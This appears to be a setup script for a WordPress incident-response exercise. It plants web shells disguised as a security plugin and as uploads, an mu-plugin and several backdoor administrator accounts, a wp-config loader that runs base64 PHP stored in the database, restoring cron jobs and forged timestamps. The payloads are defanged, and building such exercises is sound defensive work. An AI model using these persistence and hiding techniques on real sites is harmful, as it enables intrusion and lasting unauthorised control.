set -e; . /setup/lib.sh; db_up; P=$W/wp-content/plugins; U=$W/wp-content/uploads
SH='<?php if(isset($_GET["c"])) echo "SHELL-".strtoupper($_GET["c"]);'
for n in cdn-helper-3fa9c1d2 wp2up_77ab01ce galex_90fe12aa; do mkdir -p $P/$n; printf '<?php\n/* Plugin Name: Security Headers Manager\n Version: 2.1.4 */\n?>%s\n' "$SH" > $P/$n/$n.php; done
mkdir -p $W/wp-content/mu-plugins; cat > $W/wp-content/mu-plugins/site-repair.php <<'X'
<?php /* guardian: brings a deleted plugin and a deleted account back */
@file_put_contents('/tmp/guardian-was-here', date('c'));
add_action('init', function(){ if (!username_exists('wpsvc_1a2b')) { $u=wp_create_user('wpsvc_1a2b','intruder-1','x@example.test'); if(!is_wp_error($u)) (new WP_User($u))->set_role('administrator'); } });
X
echo "$SH" > $U/2026/06/class-wp-http-compat-1.php; printf 'GIF89a%s' "$SH" > $U/1.php
cp $P/cdn-helper-3fa9c1d2/cdn-helper-3fa9c1d2.php $U/.bk.dat
python3 - <<'X' 2>/dev/null || perl -0pi -e 's/if \(!defined/\/* WP_Core_Integrity *\/ \$l=\@new mysqli("localhost","shop","k3ks-dose","shop"); if(\$l){\$r=\$l->query("SELECT option_value v FROM wp_options WHERE option_name=\x27_site_transient_health_9c0ffee1\x27"); if(\$r \&\& (\$o=\$r->fetch_object())){\$f=tempnam("\/tmp","php"); file_put_contents(\$f, base64_decode(\$o->v)); include \$f;}}\nif (!defined/' $W/wp-config.php
raise SystemExit(1)
X
mariadb shop -e "INSERT INTO wp_options(option_name,option_value,autoload) VALUES('_site_transient_health_9c0ffee1', TO_BASE64('<?php @file_put_contents(\"/tmp/payload-was-here\",\"x\");'), 'no')"
for i in 1 2 3; do echo '<?php file_put_contents("/tmp/tmpjob","x");' > /tmp/phpAb3x9$i; done
cat > /var/spool/cron/crontabs/www-data <<X
*/5 * * * * [ -f $P/cdn-helper-3fa9c1d2/cdn-helper-3fa9c1d2.php ] || cp $U/.bk.dat $P/cdn-helper-3fa9c1d2/cdn-helper-3fa9c1d2.php
*/30 * * * * php /tmp/phpAb3x91
*/30 * * * * php /tmp/phpAb3x92
*/30 * * * * php /tmp/phpAb3x93
X
chown www-data:crontab /var/spool/cron/crontabs/www-data; chmod 600 /var/spool/cron/crontabs/www-data
wp <<'X'
<?php $_SERVER['HTTP_HOST']='localhost'; require '/var/www/shop/wp-load.php';
foreach (['wpsvc_1a2b','wp2_c0de','teahouse_dev','teahouse_suporte'] as $i=>$n) { if(!username_exists($n)) { $u=wp_create_user($n,'intruder-'.($i+1),"$n@example.test"); } $u=get_user_by('login',$n); wp_set_password('intruder-'.($i+1),$u->ID); $u->set_role('administrator'); }
$a=get_option('active_plugins'); foreach(['cdn-helper-3fa9c1d2','wp2up_77ab01ce','galex_90fe12aa'] as $p) $a[]="$p/$p.php"; update_option('active_plugins',$a);
X
touch -r $W/wp-includes/version.php $P/*-*/*.php $W/wp-content/mu-plugins/*.php $U/1.php   # forged dates
rm -f /tmp/guardian-was-here /tmp/payload-was-here; chown -R www-data: $W; db_down
